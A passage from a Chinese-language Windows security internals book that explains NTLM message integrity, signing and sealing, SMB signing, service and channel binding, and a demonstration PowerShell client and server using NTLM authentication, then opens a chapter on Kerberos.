加密过程使用 `KeyExchangeKey` 作为 RC4 密钥。对于本节的 NTLMv2 算法，`KeyExchangeKey` 等于前面计算的 `SessionBaseKey`。因此，代码清单 13-9 在没有加密随机会话密钥时使用 `SessionBaseKey` 计算 MIC；当 AUTHENTICATE_MESSAGE 中存在加密的随机会话密钥时，则必须先用 `SessionBaseKey` 解开它，得到真正用于 MIC 和后续签名/密封密钥派生的 `ExportedSessionKey`。

在前面的 `Get-Mic` 函数中，将代码改为以下形式：

~~~
$session_base_key = Get-Md5Hmac -Key $Key -Data $Proof
$exported_session_key = $session_base_key
if ($authToken.EncryptedSessionKey.Count -gt 0) {
    $exported_session_key = Unprotect-RC4 -Key $session_base_key `
        -Data $AuthToken.EncryptedSessionKey
}
~~~

并将函数末尾的 MIC 计算改为：

~~~
Get-Md5Hmac -Key $exported_session_key -Data $data
~~~

*代码清单 13-15：根据 EncryptedRandomSessionKey 取得 ExportedSessionKey，再计算 MIC*

SSPI 的 `MakeSignature` 和 `VerifySignature` API 分别通过 PowerShell 命令 `Get-LsaContextSignature` 和 `Test-LsaContextSignature` 暴露；`EncryptMessage` 和 `DecryptMessage` 则分别对应 `Protect-LsaContextMessage` 和 `Unprotect-LsaContextMessage`。本章末尾的实战示例会进一步介绍这些加密命令。现在先通过代码清单 13-16 看一个签名操作的简单示例。

~~~
❶ PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext $server $client
PS> Update-LsaClientContext $client $server
PS> Update-LsaServerContext $server $client
PS> $msg = $(0, 1, 2, 3)
❷ PS> $sig = Get-LsaContextSignature -Context $client -Message $msg
PS> $sig | Out-HexDump
01 00 00 00 A7 6F 57 90 8B 90 54 2B 00 00 00 00

❸ PS> Test-LsaContextSignature -Context $server -Message $msg -Signature $sig
True

❹ PS> Test-LsaContextSignature -Context $server -Message $msg -Signature $sig
False
~~~

*代码清单 13-16：生成并验证消息签名*

首先，我们完成客户端与服务器之间的身份验证，以启用完整性保护❶。随后，客户端身份验证上下文为一个简单的 4 字节消息生成签名❷。这里假设消息将发送给服务器进行验证；如果要反过来验证，只需使用不同的身份验证上下文。生成的签名以十六进制形式显示。

接着，使用服务器身份验证上下文调用 `Test-LsaContextSignature`，验证该签名❸。命令返回一个布尔值，表示签名是否有效。第一次验证返回 `True`。但再次验证同一个签名❹时，结果变成了 `False`。原因在于客户端和服务器身份验证上下文都会维护一个*序列号*，初始值为 0。每次执行签名或加密操作时，序列号都会递增。签名中会包含当前序列号，服务器据此检测旧签名是否被重放。

在代码清单 13-16 中，客户端使用序列号 0 生成签名。服务器第一次验证时，其序列号同样为 0，因此验证成功。验证完成后，服务器的序列号递增为 1。再次提交相同签名时，序列号不再匹配，验证自然失败。

NTLM 的旧式密封算法使用 RC4；RC4 已不适合现代安全设计，不应把 NTLM 的签名/密封能力当作 TLS 的替代品。对于中继防护，关键不是“NTLM 支持签名”这一事实，而是外层协议是否强制要求并验证每条消息的签名，或是否通过 EPA 将认证上下文绑定到预期服务和 TLS 通道。

SMB 有自己的协议级签名机制，不等同于应用直接调用 SSPI 的 `MakeSignature`。SMB 使用 NTLM 或 Kerberos 建立的会话密钥作为基础，再按 SMB 方言派生或使用相应的签名密钥。SMB 2.02/2.1 使用 HMAC-SHA256，SMB 3.x 使用 AES-CMAC；较新的 Windows 还支持 AES-GMAC。若客户端或服务器要求 SMB 签名，双方必须对相应 SMB 消息进行签名和验证；仅仅“支持签名”但未要求签名，不足以形成同等保护。Windows 11 24H2 和 Windows Server 2025 起，SMB 入站和出站连接默认要求签名；旧版本环境应单独检查策略。参见 [Microsoft：Overview of SMB signing](https://learn.microsoft.com/en-us/troubleshoot/windows-server/networking/overview-server-message-block-signing) 和 [SMB security hardening](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-security-hardening)。

可以通过客户端或服务器身份验证上下文的 `SessionKey` 属性查询 NTLM 上下文的会话密钥，如代码清单 13-17 所示。这个值是安全上下文中的密钥材料，不应作为普通日志或调试输出长期保存。

~~~
PS> $server.SessionKey | Out-HexDump
F3 FA 3A E0 8D F7 EE 34 75 C5 00 9F BF 77 0E E1
PS> $client.SessionKey | Out-HexDump
F3 FA 3A E0 8D F7 EE 34 75 C5 00 9F BF 77 0E E1
~~~

*代码清单 13-17：提取身份验证上下文的会话密钥*

#### 目标名称

目标服务绑定（Service Binding）要求客户端在认证上下文中提供其希望访问的服务主体名称（SPN），并由服务端将客户端提供的名称与本服务预期的名称及策略进行比较。NTLMv2 将该名称放在 `MsvAvTargetName` AV_PAIR 中；它属于 AUTHENTICATE_MESSAGE 中的 NTLMv2 客户端挑战数据，并由 `NTProofStr` 的 HMAC 计算绑定到本次服务器质询。若同时存在 MIC，MIC 还会保护整个认证消息序列。攻击者不能在不知道相应密钥材料的情况下任意修改该目标信息。

例如，客户端可以为 HTTP 服务提供 `HTTP/app.example.test`。如果认证被转发到一个预期服务为 `CIFS/fileserver.example.test` 的 SMB 服务，服务绑定检查就可以发现目标 SPN 与当前服务不一致，并拒绝认证。这里比较的是服务主体名称，不是简单比较 TCP 连接的 IP 地址或 DNS 字符串。

创建客户端身份验证上下文时，可以通过 `Target` 参数指定目标名称：

~~~
PS> $client = New-LsaClientContext -CredHandle $credout -Target "HTTP/localhost"
~~~

在 SSPI 中，`Target` 参数对应应用传入的目标 SPN（`ClientSuppliedTargetName`）。它不应由攻击者可控的输入随意构造。若应用只能从不可信来源取得目标名称，应通过相应的 `UnverifiedTargetName` 标志明确标记；NTLM 会在 `MsvAvFlags` 中设置 `0x00000004`，让服务端知道该 SPN 来自不可信来源。服务端是否接受这种认证，应由其 EPA/服务绑定策略决定，不能只因为字符串格式像 SPN 就认为目标已经可信。参见 [MS-NLMP：Variables Exposed to the Application](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/a4a41f0d-ca27-44bf-ad1d-6f8c3a3796f2) 和 [AV_PAIR](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/83f5e789-660d-4781-8491-5f8c6641f75e)。

目标名称采用 Kerberos 使用的 SPN 格式。下一章将进一步介绍 Kerberos 如何使用 SPN。

运行 NTLM 身份验证后，可以在 NTLMv2 质询响应块中看到目标名称：

~~~
TargetName - HTTP/localhost
~~~

也可以通过服务器身份验证上下文的 `ClientTargetName` 属性读取该值：

~~~
PS> $server.ClientTargetName
HTTP/localhost
~~~

目标服务绑定需要客户端提供正确且有意选择的 SPN，服务端也必须读取并按预期名称及策略验证它。客户端从不可信来源生成 SPN 时，`UnverifiedTargetName` 标志会影响服务端的 EPA 判断。目标名称检查并不是 DNS/IP 地址校验：DNS 解析结果与 SPN 是不同层次的信息，不能简单地说 DNS 缓存污染就会自动绕过服务绑定。若服务部署在 TLS 终止代理之后，服务绑定还可作为无法直接验证 TLS 通道绑定时的补充防线；但它本身不提供与通道绑定相同的密码学保证。

#### 通道绑定

通道绑定（Channel Binding）是扩展保护身份验证（Extended Protection for Authentication，EPA）的一个组成部分。它把内层 NTLM/Kerberos 身份验证与外层 TLS 安全通道绑定起来，避免攻击者把从一个 TLS 连接取得的认证消息转发到另一个 TLS 连接。EPA 还包括服务绑定（Service Binding）：服务端可以检查客户端提交的目标 SPN。服务绑定与通道绑定职责不同；前者主要验证目标服务名称，后者提供对外层通道的密码学绑定。

对于 TLS，应用程序不应直接把证书文件或证书指纹随意填入 `ChannelBinding`。它应从 Schannel TLS 上下文调用 `QueryContextAttributes`，取得 `SECPKG_ATTR_ENDPOINT_BINDINGS` 或适用的 `SECPKG_ATTR_UNIQUE_BINDINGS`，再将完整的 `SEC_CHANNEL_BINDINGS` 结构作为 `SECBUFFER_CHANNEL_BINDINGS` 传给内层 SSPI 的 `InitializeSecurityContext` 和 `AcceptSecurityContext`。其中 endpoint binding 的应用数据以 `tls-server-end-point:` 标识，并由 TLS 服务器证书派生；它不是裸证书字节。TLS 负责验证服务器证书并保护外层通道，通道绑定则让内层认证明确关联到该通道。参见 [Microsoft：SEC_CHANNEL_BINDINGS](https://learn.microsoft.com/en-us/windows/win32/api/sspi/ns-sspi-sec_channel_bindings) 和 [Supporting EPA in a service](https://learn.microsoft.com/en-us/windows/win32/secauthn/epa-support-in-service)。

下面的示例使用相同的字节数组模拟客户端和服务器取得的通道绑定数据，以说明双方输入一致时如何完成绑定。`@(1, 2, 3)` 只是演示数据，不是 TLS 环境中可直接使用的真实通道绑定值：

~~~
PS> $binding = [byte[]]@(1, 2, 3)
PS> $client = New-LsaClientContext -CredHandle $credout -ChannelBinding $binding
PS> $server = New-LsaServerContext -CredHandle $credin -ChannelBinding $binding
~~~

在实际服务中，客户端和服务器必须分别从各自的 TLS 连接取得通道绑定数据。若两个连接不是同一个预期 TLS 端点，绑定值就应不同，服务器在强制验证时应拒绝不匹配的认证。

`ChannelBinding` 对应 NTLMv2 客户端挑战中的 `MsvAvChannelBindings` AV_PAIR。其值是对完整 `SEC_CHANNEL_BINDINGS` 结构及其后续数据计算的 MD5 哈希；全零哈希表示没有提供通道绑定。注意，`SEC_CHANNEL_BINDINGS` 头部包含八个 32 位字段，总长 32 字节；其中 `dwApplicationDataOffset` 指向紧随头部的应用数据。下面的 PowerShell 函数构造一个没有 initiator/acceptor 地址、只有三字节应用数据的示例结构。

~~~
PS> function Get-BindingHash {
    Param(
         [byte[]]$ChannelBinding
    )
    $stm = [System.IO.MemoryStream]::new()
    $writer = [System.IO.BinaryWriter]::new($stm)
    $writer.Write(0) # dwInitiatorAddrType
    $writer.Write(0) # cbInitiatorLength
    $writer.Write(0) # dwInitiatorOffset
    $writer.Write(0) # dwAcceptorAddrType
    $writer.Write(0) # cbAcceptorLength
    $writer.Write(0) # dwAcceptorOffset
    $writer.Write($ChannelBinding.Count) # cbApplicationDataLength
    $writer.Write(32) # dwApplicationDataOffset
    $writer.Write($ChannelBinding) # Application Data
    [System.Security.Cryptography.MD5Cng]::new().ComputeHash($stm.ToArray())
}
PS> Get-BindingHash -ChannelBinding @(1, 2, 3) | Out-HexDump
C2 13 6F 6C 24 B5 92 4D 76 88 DD E5 2D 2E 30 DF
~~~

*代码清单 13-18：计算通道绑定哈希*

与目标名称保护一样，通道绑定必须由服务端应用和安全包实际启用并执行验证。客户端发送了绑定值，并不意味着服务器一定会检查它；如果服务端未向 `AcceptSecurityContext` 提供预期通道绑定，或配置允许缺失绑定，攻击者仍可能利用未强制执行的路径。EPA 的 `Audit` 模式只记录客户端是否提供、是否匹配绑定，不会单独阻止中继；服务端必须根据审计结果修复兼容性问题并最终强制执行适当策略。Microsoft 的 EPA 配置区分 `None`、`Allow` 和 `Require` 等级；在 `Require` 下，缺失或不匹配的绑定会导致认证失败。参见 [Microsoft：Supporting EPA in a service](https://learn.microsoft.com/en-us/windows/win32/secauthn/epa-support-in-service)。


### 工作示例

让我们用一个工作示例来结束本章，该示例使用了你在本章中学到的命令。在这个示例中，我们将开发一个简单的网络协议，该协议使用NTLM和认证上下文机制来通过网络认证用户，并提供加密和完整性验证。由于这个示例相当复杂，我将把它分成几个部分。

#### 概述

.NET框架已经自带了NegotiateStream类，它使用SSPI来认证和加密网络通信。尽管如此，你会发现自己构建一个类似的机制是很有启发性的。我们将开发的网络协议不会很健壮，甚至不安全；它仅仅是为了演示本章所描述命令的实际用途。

NTLM的安全属性（及其加密和完整性验证机制）按现代标准来看非常薄弱，所以如果你想要一个健壮的加密网络协议，请使用TLS。TLS可以通过.NET中的SslStream类获得。

图13-4展示了我们将构建的协议的基本概述。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure13-4.webp)

图13-4：网络协议概述

我们将使用TCP来促进客户端和服务器之间的通信❶。TCP是一种可靠协议，几乎内置在地球上的每个计算设备中——但由于它是一种流式协议，你发送或接收的消息之间没有分隔。我们需要一种方法来分割流，以便客户端和服务器知道它们何时读取了单个消息。为了简单起见，我们将数据作为ASCII文本发送，并在末尾添加换行符来表示消息的结束。

一旦建立了TCP连接，我们将执行NTLM认证❷。由于NTLM的认证令牌是二进制的，我们将使用base64算法对它们进行编码，该算法将二进制数据转换为由64个ASCII字符组成的文本字符串。

然后我们可以在客户端和服务器之间来回发送消息❸。我们将使用Protect-LsaContextMessage和Unprotect-LsaContextMessage PowerShell命令来加密和解密数据。由于加密过程会生成加密消息和单独签名，我们将它们作为两个独立的base64文本行发送。

#### 代码模块

客户端和服务器将执行许多相同的任务，例如发送和接收消息，因此将这些代码放入一个单独的模块中，以便双方都能轻松引用，是合理的。为示例代码创建一个目录，并将代码清单 13-19复制到其自己的文件中，命名为*network_protocol_common.psm1*，因为服务器和客户端实现都需要访问它。

```
Import-Module NtObjectManager
function Get-SocketClient {
    param(
        [Parameter(Mandatory)]
        $Socket
    )

    $Socket.Client.NoDelay = $true
    $stream = $Socket.GetStream()
    $reader = [System.IO.StreamReader]::new($stream)
    $writer = [System.IO.StreamWriter]::new($stream)
    $writer.AutoFlush = $true
    return @{
        Reader = $reader
        Writer = $writer
    }
}

function Send-Message {
    param(
        [Parameter(Mandatory)]
        $Client,
        [Parameter(Mandatory)]
        $Message
    )

    Write-Verbose "Sending Message"
    Format-HexDump -Byte $Message -ShowAll | Write-Verbose
    $text = [System.Convert]::ToBase64String($Message)
    $Client.Writer.WriteLine($text)
}

function Receive-Message {
    param(
        [Parameter(Mandatory)]
        $Client
    )

    $text = $Client.Reader.ReadLine()
    $ba = [System.Convert]::FromBase64String($text)
    Write-Verbose "Received Message"
    Format-HexDump -Byte $ba -ShowAll | Write-Verbose

    Write-Output -NoEnumerate $ba
}

function Send-TextMessage {
    param(
        [Parameter(Mandatory)]
        $Client,
        [Parameter(Mandatory)]
        $Message,
        [Parameter(Mandatory)]
        $Context
    )

    $bytes = [System.Text.Encoding]::UTF8.GetBytes($Message)
    $enc = Protect-LsaContextMessage -Context $Context -Message $bytes
    Send-Message -Client $Client -Message $enc.Message
    Send-Message -Client $Client -Message $enc.Signature
}

function Receive-TextMessage {
    param(
        [Parameter(Mandatory)]
        $Client,
        [Parameter(Mandatory)]
        $Context
    )

    $msg = Receive-Message -Client $Client
    if ($msg.Length -eq 0) {
        return ""
    }

    $sig = Receive-Message -Client $Client
    if ($sig.Length -eq 0) {
        return ""
    }

    $dec = Unprotect-LsaContextMessage -Context $Context -Message $msg -Signature $sig
    [System.Text.Encoding]::UTF8.GetString($dec)
}

Export-ModuleMember -Function 'Get-SocketClient', 'Send-Message',
'Receive-Message', 'Send-TextMessage', 'Receive-TextMessage'
```

*代码清单 13-19：协议的共享模块代码*

模块代码包含五个函数。第一个函数Get-SocketClient接受一个已连接的TCP套接字，并创建一个StreamReader和StreamWriter类。这些类允许你从二进制流中读取和写入文本行，在这种情况下是通过网络。我们还设置了套接字的NoDelay属性，该属性禁用了所谓的Nagle算法。该算法的细节超出了本书的范围，但它确保写入套接字的数据立即发送到网络，而不是被缓冲。

接下来的两个函数Send-Message和Receive-Message通过TCP套接字发送和接收二进制消息。要发送消息，我们首先将二进制数据转换为base64字符串，然后将其写入writer对象。对于接收函数，我们执行相反的操作，从TCP套接字读取一行，并将其从base64转换回二进制数据。请注意，我们使用Write-Verbose PowerShell命令打印我们发送和接收的消息。默认情况下，PowerShell不会显示这种详细输出；我稍后会向你展示如何启用它。

最后两个函数Send-TextMessage和Receive-TextMessage发送和接收加密的文本消息。要发送加密消息，我们使用UTF8文本编码将消息转换为二进制数据，这允许我们在字符串中使用任何Unicode字符。然后我们使用Protect-LsaContextMessage命令加密二进制数据。我们必须使用现有的Send-Message命令将加密数据和签名作为单独的行发送。同样，要接收数据，我们执行发送操作的逆操作。

#### 服务器实现

我们将从实现服务器开始，因为没有服务器，测试任何客户端代码都会很困难。代码清单 13-20包含服务器实现。

```
❶ param(
    [switch]$Global,
    [int]$Port = 6543
)

❷ Import-Module "$PSScriptRoot\network_protocol_common.psm1"
$socket = $null
$listener = $null
$context = $null
$credin = $null

try {
  ❸ $Address = if ($Global) {
        [ipaddress]::Any
    } else {
        [ipaddress]::Loopback
    }

  ❹ $listener = [System.Net.Sockets.TcpListener]::new($Address, $port)
    $listener.Start()
    $socket = $listener.AcceptTcpClient()
    $client = Get-SocketClient -Socket $socket
    Write-Host "Connection received from $($socket.Client.RemoteEndPoint)"

  ❺ $credin = New-LsaCredentialHandle -Package "NTLM" -UseFlag Inbound
    $context = New-LsaServerContext -CredHandle $credin
-RequestAttribute Confidentiality

  ❻ $neg_token = Receive-Message -Client $client
    Update-LsaServerContext -Server $context -Token $neg_token
    Send-Message -Client $client -Message $context.Token.ToArray()
    $auth_token = Receive-Message -Client $client
    Update-LsaServerContext -Server $context -Token $auth_token

    if (!(Test-LsaContext -Context $context)) {
        throw "Authentication didn't complete as expected."
    }

  ❼ $target = "BOOK/$($socket.Client.LocalEndPoint.Address)"
    if ($context.ClientTargetName -ne $target) {
        throw "Incorrect target name specified: $($context.ClientTargetName)."
    }

    $user = Use-NtObject($token = Get-LsaAccessToken -Server $context) {
        $token.User
    }
    Write-Host "User $user has authenticated."
  ❽ Send-TextMessage -Client $client -Message "OK" -Context $context

  ❾ $msg = Receive-TextMessage -Client $client -Context $context
    while($msg -ne "") {
        Write-Host "> $msg"
        $reply = "User {0} said: {1}" -f $user, $msg.ToUpper()
        Send-TextMessage -Client $client -Message $reply -Context $context
        $msg = Receive-TextMessage -Client $client -Context $context
    }
} catch {
    Write-Error $_
} finally {
    if ($null -ne $socket) {
        $socket.Close()
    }
    if ($null -ne $listener) {
        $listener.Stop()
    }
    if ($null -ne $context) {
        $context.Dispose()
    }
    if ($null -ne $credin) {
        $credin.Dispose()
    }
}
```

*代码清单 13-20：一个简单的服务器实现*

将这段代码复制到与代码清单 13-19中模块文件相同的目录下，并保存为 *network_protocol_server.ps1*。

我们首先定义一些参数❶。如果你将代码作为脚本使用，可以通过在命令行接受参数的方式使其像函数一样工作。这样可以轻松更改脚本的行为。在本例中，我们定义了一个 `Global` 参数，它将更改我们绑定 TCP 服务器的网络接口，以及一个 `Port` 参数，即 TCP 端口号。

接下来，我们导入公共模块❷。这确保了代码清单 13-19中定义的函数可供服务器使用。然后我们设置绑定地址❸。如果设置了 `Global`，则绑定到 `Any`，这代表所有网络接口；否则，仅绑定到回环地址，该地址只能从本地访问。

> 注意
>
> *在测试服务器代码时，通常只绑定到回环地址。这可以确保网络上的其他计算机无法连接到你的服务器并可能滥用其功能。只有当你确信编写的任何代码都是安全的，或者处于没有其他参与者的网络中时，才绑定到所有网络接口。*

确定地址后，我们创建 `TcpListener` 类的实例，并绑定到地址和 TCP 端口❹。我们调用 `Start` 开始监听新连接，并通过调用 `AcceptTcpClient` 等待连接。此时，如果没有客户端，脚本将在此处停止。当建立连接时，我们将收到一个已连接的套接字对象，可以使用 `Get-SocketClient` 命令将其转换为客户端。然后我们打印出已连接客户端的地址。

现在，我们可以为 NTLM 设置新的服务器身份验证上下文❺，指定 `Confidentiality` 请求属性，以授予我们加密和解密消息的能力。然后我们与客户端协商身份验证❻。如果身份验证失败，或者在收到 `AUTHENTICATE` 令牌后仍未完成身份验证，我们将抛出错误以停止服务器脚本。

我们还会检查客户端在身份验证期间是否提供了合适的目标名称❼。其格式应为 *BOOK/<ADDRESS>*，其中 *<ADDRESS>* 是服务器的 IP 地址。如果目标名称不匹配，我们也会抛出致命错误。为了确认已认证用户的身份，我们从上下文中查询 `Token` 对象并打印用户名。为了告知客户端身份验证成功，我们发送一条确认消息❽。我们对该消息进行加密，以确保会话密钥匹配。

最后，我们可以开始接收来自客户端的文本消息❾。我们读取一条文本消息，如前所述，该消息将根据协商的身份验证上下文进行解密和验证。为了证明其被正确接收，我们将消息写入控制台。然后，我们将消息返回给客户端，在消息中附加用户名并将文本转换为大写，以示友好。

如果我们收到空消息，则将其视为关闭服务器的信号；我们只接受这一个连接。在退出脚本之前，我们确保清理资源，例如 TCP 服务器。现在让我们来看客户端的实现。

#### 客户端实现

在大多数情况下，客户端实现的是服务器的反向操作。代码清单 13-21 展示了其代码。将其复制到与代码清单 13-19中模块文件相同的目录下，命名为 *network_protocol_client.ps1*。

```
❶ param(
    [ipaddress]$Address = [ipaddress]::Loopback,
    [int]$Port = 6543
)

Import-Module "$PSScriptRoot\network_protocol_common.psm1"

$socket = $null
$context = $null
$credout = $null

try {
  ❷ $socket = [System.Net.Sockets.TcpClient]::new()
    $socket.Connect($Address, $port)
    $client = Get-SocketClient -Socket $socket
    Write-Host "Connected to server $($socket.Client.RemoteEndPoint)"

  ❸ $credout = New-LsaCredentialHandle -Package "NTLM" -UseFlag Outbound
    $context = New-LsaClientContext -CredHandle $credout
-RequestAttribute Confidentiality -Target "BOOK/$Address"
    Send-Message -Client $client -Message $context.Token.ToArray()
    $chal_token = Receive-Message -Client $client
    Update-LsaClientContext -Client $context -Token $chal_token
    Send-Message -Client $client -Message $context.Token.ToArray()

    if (!(Test-LsaContext -Context $context)) {
        throw "Authentication didn't complete as expected."
    }

  ❹ $ok_msg = Receive-TextMessage -Client $client -Context $context
    if ($ok_msg -ne "OK") {
        throw "Failed to authenticate."
    }

  ❺ $msg = Read-Host -Prompt "MSG"
    while($msg -ne "") {
        Send-TextMessage -Client $client -Context $context -Message $msg
        $recv_msg = Receive-TextMessage -Client $client -Context $context
        Write-Host "> $recv_msg"
        $msg = Read-Host -Prompt "MSG"
    }

} catch {
    Write-Error $_
} finally {
    if ($null -ne $socket) {
        $socket.Close()
    }
    if ($null -ne $context) {
        $context.Dispose()
    }
    if ($null -ne $credout) {
        $credout.Dispose()
    }
}
```

*代码清单 13-21：客户端实现*

同样，我们首先定义一些参数❶。在本例中，我们指定要连接的 IP 地址及其 TCP 端口。默认情况下，客户端将连接到 TCP 端口 6543 上的回环地址。接下来，我们需要创建 TCP 套接字❷。因为是客户端，我们可以直接创建 `TcpClient` 对象来连接地址和端口。然后，我们可以像服务器实现中那样，将套接字包装到流读取器和写入器中。

我们创建一个客户端身份验证上下文，以便向服务器进行身份验证 ❸。为此，我们将使用当前用户的凭据，但如有必要，您可以更改此行为。我们还指定目标名称，使其与服务器的目标名称匹配；如果不这样做，服务器将断开我们的连接。我们验证能够读取服务器发送的OK消息 ❹。如果我们没有收到任何内容，或者消息不符合我们的预期，则明确表明身份验证失败。

> 注意
>
> *通常，您不应在网络协议中向客户端返回详细的错误信息。发送简单的OK消息，或完全不发送任何内容，可能无助于诊断问题，但可以防止攻击者找出身份验证失败的原因。例如，如果我们向客户端发送BADPASSWORD消息表示密码错误，或发送BADUSER消息表示用户未知，攻击者就能区分这两种情况，并尝试对有效用户进行暴力破解密码或枚举有效用户名。*

如果身份验证完成，我们现在应该拥有一个有效的连接，因此可以开始发送消息。我们从控制台读取一行文本 ❺ 并将其发送到服务器。然后，我们等待回复并将其打印到控制台。如果我们输入空行，循环应退出，TCP套接字应关闭。这应导致服务器收到空消息，此时服务器也可以退出。

#### NTLM身份验证测试

让我们测试刚刚编写的客户端和服务器。为此，您需要两个PowerShell控制台。在第一个控制台中，使用以下命令运行服务器脚本：


```
PS> .\network_protocol_server.ps1
```


然后，在第二个控制台中，运行客户端。当您看到MSG提示时，输入一条消息（例如Hello）发送到服务器。客户端的输出应类似于以下内容：


```
PS> .\network_protocol_client.ps1
Connected to server 127.0.0.1:6543
MSG: Hello
> User GRAPHITE\user said: HELLO
MSG:
```


在服务器控制台中，输出应显示以下内容：


```
Connection received from 127.0.0.1:60830
User GRAPHITE\user has authenticated.
> Hello
```


现在，如果您在客户端再次按ENTER而不输入消息，客户端和服务器都应无错误退出。

您可以修改脚本以使其执行不同操作。例如，如果您想使用不同的TCP端口，可以为脚本指定Port参数。以下展示了如何将服务器端口设置为11111；客户端的更改方式相同：


```
PS> .\network_protocol_server.ps1 -Port 11111
```


最后，让我们重新审视公共模块代码中Write-Verbose命令的使用。您可能已经注意到，在使用客户端和服务器时，详细输出不会打印到控制台。如果您想查看输出，可以通过更改$VerbosePreference全局变量的值来启用它。此变量通常具有SilentlyContinue值，该值会忽略详细输出。如果将其更改为Continue，详细输出将显示。代码清单 13-22 在连接客户端之前更改了此值。




```
PS> $VerbosePreference = "Continue"
PS> .\network_protocol_client.ps1
VERBOSE: Importing function 'Get-SocketClient'.
VERBOSE: Importing function 'Receive-Message'.
VERBOSE: Importing function 'Receive-TextMessage'.
VERBOSE: Importing function 'Send-Message'.
VERBOSE: Importing function 'Send-TextMessage'.
Connected to server 127.0.0.1:6543
VERBOSE: Sending Message
VERBOSE:           00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 4E 54 4C 4D 53 53 50 00 01 00 00 00 B7 B2 08 E2  - NTLMSSP.........
00000010: 09 00 09 00 2D 00 00 00 05 00 05 00 28 00 00 00  - ....-.......(...
--snip--
```


*代码清单 13-22：为客户端启用详细输出*

您可以观察到，我们现在看到了发送到服务器的第一个NTLM身份验证令牌的一部分。当您在客户端和服务器之间来回发送消息时，您可以通过查看十六进制输出来验证数据是否已加密。

这个示例相当长，但应该能让您更好地了解网络身份验证在真实网络场景中是如何工作的。

### 总结

本章描述了 NTLM 网络身份验证协议，并通过 PowerShell 示例展示了 SSPI 如何建立客户端与服务器的安全上下文。我们分析了 NEGOTIATE、CHALLENGE 和 AUTHENTICATE 三类消息，区分协议能力标志、NTLM 版本配置以及应用协议负责传输认证令牌的职责。

随后，我们逐步推导 NTLMv2 的密码学数据：密码经 NT OWF 得到 NT 哈希，用户名和域名参与计算 `ResponseKeyNT`；服务器质询与客户端挑战结构共同生成 `NTProofStr`，再派生 `SessionBaseKey`、`KeyExchangeKey` 和 `ExportedSessionKey`。这些密钥承担不同职责。MIC 用于保护认证握手消息；SSPI 签名/密封及 SMB 等外层协议则使用会话密钥保护认证完成后的应用数据。MIC 不能与每条应用消息的签名混为一谈。

最后，我们分析了 NTLM 中继与反射攻击，并区分几种防护的作用范围：活动服务器质询记录主要限制本机反射；要求外层协议签名可保护后续消息免遭篡改和伪造；目标服务绑定检查客户端提交的 SPN；通道绑定将内层认证关联到外层 TLS 通道。EPA 结合服务绑定与通道绑定，只有在服务端实际验证并强制执行时才构成有效防护。章节还通过一个简化 TCP 示例展示认证上下文、消息签名和密封的使用，同时明确指出该示例不是可直接部署的安全协议。

现在您已经了解网络身份验证以及生成和使用认证上下文的 API，下一章将重点介绍更复杂的 Kerberos 身份验证协议。

## 14. Kerberos

Windows 2000 引入 Kerberos，将其作为 AD 域环境中主要的域身份验证机制。Netlogon 仍承担安全通道、部分身份验证与域相关服务等职责，并未被 Kerberos 整体取代。本章将以前一章介绍的交互式域身份验证为基础，进一步说明用户如何通过 Kerberos 向 Windows 域完成身份验证。

我们首先分析 Kerberos 的工作方式，包括协议所使用的加密密钥如何生成，以及 Kerberos 身份验证令牌如何解密。理解这些内部机制后，再进一步讨论身份验证委派，以及 Kerberos 在用户到用户（User-to-User）身份验证中的作用。

Kerberos 最初于 20 世纪 80 年代在麻省理工学院（MIT）开发。Microsoft 采用的是 Kerberos 第 5 版。该版本于 1993 年通过 RFC 1510 发布，并在 2005 年由 RFC 4120 更新。Microsoft 还对协议进行了若干修改，以满足 Windows 的具体需求；本章会介绍其中一些改动。

### 使用 Kerberos 进行交互式身份验证

Kerberos 通过可信的 KDC 分配票据与会话密钥。票据表达 KDC 对安全主体身份和凭据的确认，接收者还需验证请求方掌握相应的会话密钥。系统可以利用票据中的身份信息判断用户是否有权访问某项服务，例如文件服务器。举例来说，用户请求打开文件时，可以将票据随请求发送给文件服务器。服务器验证票据有效后，再通过类似访问检查的机制决定是否允许用户访问文件。

Kerberos 解决了如何在不安全的网络中安全分发票据，以及如何验证票据有效性的问题。它通过共享密钥对票据进行加密和验证。通常，这些密钥由用户密码派生。Active Directory 不会以明文形式存储用户密码，而是保存身份验证所需的密钥材料。

#### 初始用户身份验证

图 14-1 展示了客户端计算机与运行密钥分发中心（Key Distribution Center，KDC）的域控制器之间，最初的 Kerberos 用户身份验证过程。KDC 负责向用户颁发 Kerberos 票据，并管理身份验证过程中使用的会话密钥。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-1.webp)

图 14-1：Kerberos 身份验证概览

在普通密码登录场景中，LSA 中的 Kerberos 安全包根据用户凭据及加密类型取得账户长期密钥❶。AES 的密码到密钥派生涉及盐值（Salt）等参数，历史 RC4-HMAC 则采用不同的密钥生成方式。不能把所有长期密钥都视为 NT 哈希。Kerberos 使用*领域（Realm）*表示身份验证所覆盖的范围。在 Windows 中，领域通常就是包含该用户的域的 DNS 名称，例如 *mineral.local*。Kerberos 主体常以 `user@MINERAL.LOCAL` 这样的形式表示。AD 的用户主体名称（User Principal Name，UPN）通常形如 `user@mineral.local`，但它属于目录登录名称，可具有备用 UPN 后缀，不能机械地将该后缀等同于 Realm。

随后，LSA 构造一条*认证服务请求（Authentication Service Request，AS-REQ）*消息，并通过网络发送给 KDC 中的认证服务（AS）❷。AS-REQ 包含用户名、领域以及*预身份验证数据（Pre-authentication Data）*。预身份验证数据是当前时间的加密值，使用由用户密码派生的共享密钥进行加密。

在常见的密码式预身份验证中，认证服务根据请求中的用户名和领域，从密钥数据库中查找对应的长期密钥，再尝试解密预身份验证数据❸。该数据通常是由用户长期密钥保护的时间戳；KDC 会验证其格式、时间有效性及适用账户策略，以确认请求方掌握相应密钥。这里描述的是密码式预身份验证，不代表所有 Kerberos 初始认证都必须使用加密时间戳；例如 PKINIT 使用公钥机制完成初始认证。

接下来，认证服务生成一张*票据授予票据（Ticket-Granting Ticket，TGT）*，并使用特殊账户 `krbtgt` 的长期密钥保护 TGT 的加密部分。普通客户端只能看到票据外层元数据，不能打开受保护内容。

